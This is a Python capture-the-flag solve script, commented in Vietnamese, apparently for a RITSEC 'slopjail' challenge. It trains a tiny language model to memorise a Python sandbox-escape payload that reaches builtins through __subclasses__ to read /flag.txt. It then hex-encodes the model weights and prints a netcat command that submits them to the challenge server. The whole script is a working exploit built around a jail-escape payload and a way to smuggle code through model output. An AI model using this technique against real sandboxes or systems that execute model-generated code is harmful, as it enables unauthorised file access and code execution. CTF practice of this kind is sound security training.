import os
import sys
import torch
from transformers import AutoConfig, AutoModelForCausalLM, PreTrainedTokenizerFast

def main():
    model_dir = "model"
    if not os.path.exists(model_dir):
        print(f"Error: Directory '{model_dir}' không tồn tại.")
        sys.exit(1)

    print("[1] Loading config and tokenizer...")
    tokenizer = PreTrainedTokenizerFast.from_pretrained(model_dir)
    config = AutoConfig.from_pretrained(model_dir)

    print("[2] Khởi tạo mô hình ngẫu nhiên từ config...")
    model = AutoModelForCausalLM.from_config(config)

    # Đoạn mã độc (payload) ta muốn model sinh ra
    payload = "[x for x in ().__class__.__base__.__subclasses__() if x.__name__ == '_wrap_close'][0].__init__.__globals__['__builtins__']['open']('/flag.txt').read()"
    
    # Nối <bos> ở đầu và <eos> ở cuối để quá trình train chuẩn xác
    input_text = "<bos>" + payload + "<eos>"
    input_ids = tokenizer.encode(input_text, return_tensors="pt")

    print(f"[3] Bắt đầu train để model học vẹt payload ({len(payload)} ký tự)...")
    optimizer = torch.optim.AdamW(model.parameters(), lr=0.01)
    model.train()

    # Train khoảng tối đa 1000 epochs, thường hội tụ sau < 100 epochs
    for epoch in range(1000):
        optimizer.zero_grad()
        outputs = model(input_ids, labels=input_ids)
        loss = outputs.loss
        loss.backward()
        optimizer.step()
        
        # Khi loss đủ nhỏ thì có nghĩa là nó đã học vẹt hoàn toàn
        if loss.item() < 0.001:
            print(f"[*] Hội tụ thành công tại epoch {epoch} với loss {loss.item():.6f}")
            break

    # Kiểm tra xem mô hình sinh text có chuẩn payload 100% không
    model.eval()
    print("[4] Đang thử sinh chữ (Generate) từ mô hình...")
    test_ids = tokenizer.encode("<bos>", return_tensors="pt")
    
    with torch.no_grad():
        output_ids = model.generate(
            test_ids,
            max_new_tokens=256,
            do_sample=False,  # Greedy decoding (không chọn ngẫu nhiên)
            pad_token_id=tokenizer.pad_token_id,
            eos_token_id=tokenizer.eos_token_id,
        )

    generated_ids = output_ids[0, test_ids.shape[1]:]
    generated_slop = tokenizer.decode(generated_ids, skip_special_tokens=True)
    
    if generated_slop == payload:
        print("[*] Tuyệt vời! Mô hình sinh ra payload hoàn hảo.")
    else:
        print("[!] Có lỗi xảy ra, payload không khớp.")
        print(generated_slop)
        sys.exit(1)

    print("[5] Lưu file trọng số ra file hex...")
    out_dir = "out_model"
    model.save_pretrained(out_dir, safe_serialization=True)

    safetensors_path = os.path.join(out_dir, "model.safetensors")
    with open(safetensors_path, "rb") as f:
        hex_data = f.read().hex()

    print(f"Kích thước file: {len(hex_data)//2} bytes (Limit: 500000)")

    with open("payload.txt", "w") as f:
        f.write(hex_data + "\n")
        
    print("\n[+] Xong! Hex string được lưu ở 'payload.txt'.")
    print("Bây giờ bạn có thể lấy cờ bằng lệnh sau:")
    print("cat payload.txt | nc slopjail.ctf.ritsec.club 1900")

if __name__ == "__main__":
    main()